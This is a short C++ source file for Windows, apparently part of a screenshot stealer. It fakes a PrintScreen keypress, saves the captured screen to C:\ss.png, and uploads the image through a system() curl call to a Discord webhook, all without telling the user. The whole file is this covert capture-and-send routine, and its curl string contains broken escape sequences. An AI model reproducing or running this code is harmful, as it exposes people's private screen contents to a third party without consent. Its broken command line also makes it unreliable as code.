#include <iostream>
#include <windows.h>
#include <vector>
#include <atlimage.h>
#include <fstream>
#include <thread>

void screenShot() {
	keybd_event(VK_SNAPSHOT, 0, 0, 0);
	keybd_event(VK_SNAPSHOT, 0, KEYEVENTF_KEYUP, 0);
	
	Sleep(100);

	OpenClipboard(NULL);
	HBITMAP hBitmap = (HBITMAP)GetClipboardData(CF_BITMAP);
	CloseClipboard();
	
	std::string imageURL = "C:\\ss.png";
	CImage img;
	img.Attach(hBitmap);
	img.Save(L"C:\\ss.png");
	img.Detach();
	
	Sleep(100);
	
	std::string send = "curl -F \file=@C:\\ss.png\ https://discord.com/api/webhooks/";
	system(send.c_str());
}

int main() {

	screenShot();

	return 0;
}